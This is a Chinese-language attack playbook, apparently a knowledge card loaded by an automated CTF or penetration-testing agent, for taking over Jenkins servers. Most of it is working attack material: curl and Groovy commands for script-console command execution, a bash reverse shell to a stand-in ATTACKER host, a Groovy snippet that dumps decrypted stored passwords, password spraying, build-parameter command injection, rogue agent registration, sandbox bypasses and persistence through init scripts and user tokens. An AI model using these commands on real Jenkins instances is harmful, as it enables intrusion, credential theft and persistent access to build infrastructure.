---
title: Jenkins RCE：脚本控制台、匿名面与凭据攻击
categories: ["web"]
topics: ["脚本控制台 Groovy", "匿名读与用户枚举", "构建触发器", "凭据与插件攻击面"]
signals: ["/script", "X-Jenkins", "/api/json", "/crumbIssuer", "jnlpJars"]
load_when: 响应头含 X-Jenkins，或命中 /login、/script、/api/json 等 Jenkins 特征路径，需要从匿名读升级到 Groovy 命令执行时加载。
---

# Jenkins RCE：脚本控制台、匿名面与凭据攻击

> **适用版本**：Jenkins LTS 2.2xx–2.4xx 与周更版；授权模型（`Overall/Read`、`Overall/Administer`、Matrix 授权策略）与 CSRF 保护差异很大，端点可用性一律以实测为准。
> **最后更新**：2026-12-05
> **覆盖**：指纹与权限判定、`/script` 与 `/scriptText` Groovy 执行、匿名读与用户枚举、凭据存储与插件面、构建触发器与 Pipeline、CLI 端口与 JNLP agent。
> **参考**：Jenkins 官方 Script Console / Remote API / CLI / CSRF 文档与安全公告索引；本卡不写具体 CVE 编号，利用前以官方 advisory 核对。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：响应头 `X-Jenkins: 2.4xx` 与 `X-Jenkins-Session`（首页被反代改写时这两个头也常在）；`/login` 是含 `j_username`/`j_password` 表单的经典登录页并回显 `Jenkins ver. 2.4xx`；`GET /api/json` 返回 `{"_class":"hudson.model.Hudson","jobs":[...]}`；50000 端口 banner 形如 `Jenkins-Agent-Protocols`；`/jnlpJars/agent.jar` 可下载。

5 分钟命令清单：

```bash
J=http://target:8080
# 1) 指纹与版本
curl -s -i "$J/" | sed -n '1,15p' | grep -iE 'x-jenkins|server|set-cookie'
curl -s "$J/login" | grep -oE 'Jenkins ver\. [0-9.]+' | head -1
# 2) 匿名可读性：读得到说明 Overall/Read 对匿名开放
for p in /api/json /view/all/api/json /computer/api/json /asynchPeople/api/json /queue/api/json; do
  printf '%-32s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code} %{size_download}' "$J$p")"
done
# 3) 高价值端点 + 身份判定
curl -s "$J/whoAmI/api/json"
for p in /script /scriptText /manage /credentials/ /jnlpJars/agent.jar; do
  printf '%-28s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code} %{size_download}' "$J$p")"
done
nc -zv -w3 target 50000 2>&1
```

| 现象 | 推断 |
| --- | --- |
| `/api/json` 200 且含 jobs | 匿名具备 `Overall/Read`，凭据面与 job 配置全开 |
| `/api/json` 403 但 `/login` 200 | 匿名无读权限，转弱口令或版本相关未授权（需实测） |
| `/script` 200 且是编辑器页面 | 当前身份有 `Overall/Administer`，直接 Groovy RCE |
| `/script` 403 但 `/scriptText` 405 | 需要 POST + crumb，不代表无权限，继续验证 |
| `/whoAmI/api/json` 显示 anonymous + authorities | 直接照 authorities 判断缺哪个权限，不用猜 |
| 50000 开放 / `/jnlpJars/agent.jar` 200 | 可注册 agent 或走 CLI，常配合泄露的 SECRET |
| `/manage` 302 到 `/login` | 未认证；401 说明已认证但缺权限 |

## 核心知识点

### 1. 指纹、版本与授权模型

「能不能打」几乎完全由授权策略决定，顺序是：先版本，再匿名权限，最后才谈漏洞。

| 端点 | 含义 | 匿名常见结果 |
| --- | --- | --- |
| `/api/json` | 根 API，jobs/views | 200（Overall/Read 开放）或 403 |
| `/whoAmI/api/json` | 当前身份与 authorities | 200，显示 `anonymous` 与权限列表 |
| `/asynchPeople/api/json` | 用户列表（含邮箱） | 依赖 Overall/Read |
| `/computer/api/json` | 节点与 executor | 常与 Read 同权限 |
| `/pluginManager/api/json` | 已装插件清单 | 用于匹配插件已知问题 |
| `/manage` | 系统管理入口 | 302/403 |

CSRF 保护默认开启，所有写操作需 `Jenkins-Crumb`，且 crumb 与 session cookie 绑定。

### 2. 脚本控制台：`/script` 与 `/scriptText`

有 `Overall/Administer`（旧版本 `Overall/RunScripts`）即可执行任意 Groovy，等价于 Jenkins 进程权限的 RCE：

```bash
CRUMB=$(curl -s -c /tmp/c.txt "$J/crumbIssuer/api/json" | jq -r .crumb)
curl -s -b /tmp/c.txt "$J/scriptText" -H "Jenkins-Crumb: $CRUMB" \
  --data-urlencode 'script=println new ProcessBuilder("/bin/sh","-c","id; ls $JENKINS_HOME | head").redirectErrorStream(true).start().inputStream.text'
```

常用片段：

```groovy
// 命令执行 + 回显
println new ProcessBuilder("/bin/sh","-c","id; hostname").redirectErrorStream(true).start().inputStream.text
// 反弹 shell（回显被 WAF 截断时优先外带）
new ProcessBuilder("bash","-c","bash -i >& /dev/tcp/ATTACKER/4444 0>&1").start()
```

- `/script` 是 GET 编辑器页，`/script?script=...` 也能提交但长 payload 受 URL 长度限制，优先 `/scriptText` POST。
- 执行身份是 Jenkins 主进程用户（常为 `jenkins`），可读 `$JENKINS_HOME` 全部内容。
- `/script` 403 但 `/scriptText` 可用时，说明权限判定只挂在页面 handler 上，直接打 text 接口。

### 3. 匿名读：不执行也能拿大量情报

`Overall/Read` 对匿名开放时，下列路径可读，价值不亚于 RCE：

```bash
curl -s "$J/asynchPeople/api/json?pretty=1"              # 用户名 + 邮箱，做口令喷洒
curl -s "$J/job/<name>/config.xml"                        # SCM 地址、参数、<authToken>、凭据 ID
curl -s "$J/job/<name>/lastBuild/consoleText"             # 构建日志，常含 token 与内网地址
curl -s "$J/view/all/api/json?tree=jobs[name,url]"
```

- `config.xml` 的 `<scm>` 与 `<authToken>` 是横向入口；构建日志里常见被 echo 出来的环境变量与密码。
- `/user/<name>/api/json` 可确认用户是否存在；匿名读 + `Job/Build` 可写时能直接触发带参数的构建。

### 4. 凭据存储与插件攻击面

凭据在 `$JENKINS_HOME/credentials.xml`，字段由 `Secret` 加密（密钥在 `secret.key` 与 `hudson.util.Secret`），因此纯文件读取拿到密文也解不开，必须借 Jenkins 自身解密：

```groovy
import com.cloudbees.plugins.credentials.*
import com.cloudbees.plugins.credentials.common.*
CredentialsProvider.lookupCredentials(StandardUsernamePasswordCredentials.class,
  jenkins.model.Jenkins.instance, null, null).each { println "USER=${it.username} PASS=${it.password}" }
```

- `/descriptorByName/<descriptor>/checkScript` 一类「表单校验」接口常把输入交给 Groovy/表达式求值，是无需脚本控制台的执行入口（具体插件与版本需实测）。
- `fillCredentialsIdItems` 类接口会回显凭据 ID 与描述，可用于凭据枚举。
- Pipeline 的 `sh` 在 agent 上执行；能改 Pipeline 脚本就能在任何可用 agent 上执行，横向到构建机往往比 master 更值钱。

### 5. 构建触发器、Pipeline 与 CLI/agent

```bash
curl -s "$J/job/<name>/build?token=<TOKEN>"                                  # token 远程触发
curl -s "$J/job/<name>/buildWithParameters?token=<TOKEN>&CMD=id"             # 参数名须与 job 定义一致
curl -s -b /tmp/c.txt -X POST -H "Jenkins-Crumb: $CRUMB" "$J/job/<name>/build"
curl -s "$J/job/<name>/lastBuild/consoleText" | tail -40                      # 回显落在构建日志
```

- job 把参数拼进 shell（如 `sh "deploy.sh ${BRANCH}"`）时，参数即命令注入点；`config.xml` 可写则直接改构建步骤。
- CLI：`curl -sO "$J/jnlpJars/jenkins-cli.jar"`，然后 `java -jar jenkins-cli.jar -s "$J/" -auth 'user:API_TOKEN' who-am-i`；新版走 `/cli?remoting=false`，旧版走 50000 remoting。
- JNLP agent：`java -jar agent.jar -jnlpUrl "$J/computer/<node>/slave-agent.jnlp" -secret "<SECRET>" -workDir /tmp`，SECRET 来自节点配置页；注册恶意节点会出现在节点列表，属高噪声操作，赛后删除。

## 攻击链与解题流程

### Step 1 指纹与匿名权限判定

- **目的**：确认 Jenkins、版本、匿名能读什么。
- **命令**：`curl -s -i "$J/" | grep -iE 'x-jenkins|server'`、`curl -s "$J/whoAmI/api/json"`、`curl -s "$J/api/json?tree=jobs[name,url]"`。
- **前提**：HTTP 可达。
- **失败分支**：`/whoAmI` 404 → 老版本，改用 `/api/json` 与首页脚注；X-Jenkins 被剥离 → 用 `/login` 特征与 `/static/*` 哈希判版本。

### Step 2 情报收割：用户、job 配置、构建日志

- **目的**：拿用户名清单、SCM 地址、认证 token、被 echo 的口令。
- **命令**：`curl -s "$J/asynchPeople/api/json" | jq -r '.users[].user.id'`、`curl -s "$J/job/<name>/config.xml" | grep -E '<authToken>|<url>|<command>'`、`curl -s "$J/job/<name>/lastBuild/consoleText" | grep -iE 'password|token|secret'`。
- **前提**：匿名 `Overall/Read`。
- **失败分支**：全 403 → 转 Step 3；能读 job 但无 build 权限 → 只用情报横向，不强行触发构建。

### Step 3 取得有效身份

- **目的**：拿到至少 `Overall/Read` + 目标权限的账号。
- **命令**：`curl -s -o /dev/null -w '%{http_code}\n' -u 'admin:admin' "$J/api/json"`；或从泄露的 `consoleText`/`config.xml` 取 API token 后 `curl -s -u 'user:TOKEN' "$J/whoAmI/api/json"`。
- **前提**：存在可猜口令或已泄露 token；登录接口按版本为 `j_spring_security_check` 或 `j_acegi_security_check`。
- **失败分支**：触发锁号 → 停止喷洒，改从泄露凭据入手；只有 token 无密码 → token 与密码等价，可直接 Basic 认证。

### Step 4 执行：`/scriptText` 或触发器注入

- **目的**：在 master（或 agent）上执行任意命令。
- **命令**：

```bash
CRUMB=$(curl -s -c /tmp/c.txt "$J/crumbIssuer/api/json" | jq -r .crumb)
curl -s -b /tmp/c.txt "$J/scriptText" -H "Jenkins-Crumb: $CRUMB" \
  --data-urlencode 'script=println new ProcessBuilder("/bin/sh","-c","id").redirectErrorStream(true).start().inputStream.text'
```

- **前提**：`Overall/Administer`；CSRF 开启时必须有 crumb。
- **失败分支**：403 且 crumb 报错 → 去掉 crumb 再试（关闭 CSRF 的实例带头反而报错）；`Scripts not permitted to use method X` → 沙箱拦截，换 `ProcessBuilder` 或走 `/descriptorByName` 非沙箱入口。

### Step 5 取凭据、横向与清理

- **目的**：把执行权转成 flag 或内网资产，并清理现场。
- **命令**：核心知识点 4 的 Groovy 读凭据；`curl -s "$J/job/<name>/lastBuild/consoleText" | tail -30`；`curl -s -b /tmp/c.txt -X POST -H "Jenkins-Crumb: $CRUMB" "$J/job/<tmpjob>/doDelete"`。
- **前提**：Step 4 成功。
- **失败分支**：命令落在 agent 而非 master → 用 `Jenkins.instance.getNodes()` 枚举节点，或改读 `$JENKINS_HOME/credentials.xml` 判断方向。

## 常见变体与绕过

- **CSRF**：`Jenkins-Crumb` 与 session 绑定，`-c`/`-b` 必须同一个 cookie jar；关闭 CSRF 时带 crumb 反而 403。
- **`/script` 403 但 `/scriptText` 可用**：权限只挂在页面 handler 上，直接 POST text。
- **反代前缀**：`/jenkins/api/json`、`/jenkins/script`，crumb 接口同步改前缀，否则 404。
- **`X-Jenkins` 被剥离**：用 `/api/json` 的 `_class` 与 `/static/<hash>/` 判版本。
- **只读账号**：`Overall/Read` 下无 `/script`，但 `config.xml`、`consoleText`、`/pluginManager/api/json` 全开，转情报路线。
- **沙箱拒绝**：用 `ProcessBuilder` 代替 `Runtime.exec`；`"id".execute()` 依赖 PATH，容器内统一写 `/bin/sh` 全路径。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/依赖 | 用途 |
| --- | --- | --- |
| curl | 7.6x+ | API、crumb、scriptText、触发构建 |
| jq | 1.6+ | 解析 `api/json`、crumb、凭据回显 |
| jenkins-cli.jar | 与目标同大版本 | `who-am-i`、`list-jobs` |
| JDK | 11+ | 跑 CLI 与 agent.jar |
| metasploit | 6.x（`jenkins_script_console`） | 脚本控制台自动化利用 |

### 模板 1：匿名面一键盘点

```bash
J=${1:-http://target:8080}
echo "[*] version:"; curl -s -i "$J/" | grep -i '^X-Jenkins'
echo "[*] whoami:";  curl -s "$J/whoAmI/api/json" | head -c 400; echo
echo "[*] jobs:";    curl -s "$J/api/json?tree=jobs[name,url]" | jq -r '.jobs[].name' 2>/dev/null
echo "[*] users:";   curl -s "$J/asynchPeople/api/json" | jq -r '.users[].user.id' 2>/dev/null
echo "[*] plugins:"; curl -s "$J/pluginManager/api/json?depth=1&tree=plugins[shortName,version]" | head -c 600
```

### 模板 2：crumb + scriptText 执行

```bash
J=$1; SCRIPT=$2
CRUMB=$(curl -s -c /tmp/jc.txt "$J/crumbIssuer/api/json" | jq -r .crumb)
curl -s -b /tmp/jc.txt "$J/scriptText" -H "Jenkins-Crumb: $CRUMB" --data-urlencode "script=$SCRIPT"
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 不带 crumb 直接 POST | 403 `No valid crumb was included in the request` | 先 GET `/crumbIssuer/api/json`，cookie 与 crumb 同源使用 |
| crumb 与 cookie 不匹配 | 同一错误反复出现 | 确认 `-c`/`-b` 指向同一 jar，未混用旧 cookie |
| 拿 anonymous 的 403 判端点不存在 | 误判版本问题 | `/whoAmI/api/json` 看当前 authorities |
| Groovy 用 `"id".execute()` | `Cannot run program "id"` | 改 `new ProcessBuilder("/bin/sh","-c","id")` |
| 沙箱报 not permitted | 脚本被拒 | 换 ProcessBuilder 或非沙箱入口，并记录被拒方法名 |
| 凭据密文当明文用 | `credentials.xml` 里是 `{AQAAAB...}` | 必须用 Jenkins API 解密，别离线猜 |
| 触发后立刻取日志 | `consoleText` 为空或旧构建 | 先看 `/job/x/lastBuild/api/json` 的 `number` 与 `building` |

## 进阶方向

- Pipeline 全局共享库（Global Libraries）被篡改等于对所有 job 注入代码，比改单点 job 更隐蔽。
- agent 上常挂部署密钥、K8s config、云 AK/SK，横向价值高于 master 本身。
- `$JENKINS_HOME/users/*/config.xml` 含用户 API token 与 SSH 公钥，可用于持久化；`init.groovy.d/` 可写则重启即执行。
- 反代 + `X-Forwarded-User`/`X-Remote-User` 配合 Header-based 认证可实现免密登录（配置错误时）。

## 参考来源

1. Jenkins Script Console 文档 — https://www.jenkins.io/doc/book/managing/script-console/（访问于 2026-12-05）
2. Jenkins Remote Access API — https://www.jenkins.io/doc/book/using/remote-access-api/（访问于 2026-12-05）
3. Jenkins CLI 文档 — https://www.jenkins.io/doc/book/managing/cli/（访问于 2026-12-05）
4. Jenkins CSRF 保护说明 — https://www.jenkins.io/doc/book/security/csrf-protection/（访问于 2026-12-05）
5. Jenkins 安全公告索引 — https://www.jenkins.io/security/advisories/（访问于 2026-12-05）
6. Jenkins 凭据管理 — https://www.jenkins.io/doc/book/using/using-credentials/（访问于 2026-12-05）
7. Jenkins 分布式构建节点管理 — https://www.jenkins.io/doc/book/managing/nodes/（访问于 2026-12-05）
8. NVD 漏洞检索 — https://nvd.nist.gov/vuln/search（访问于 2026-12-05）
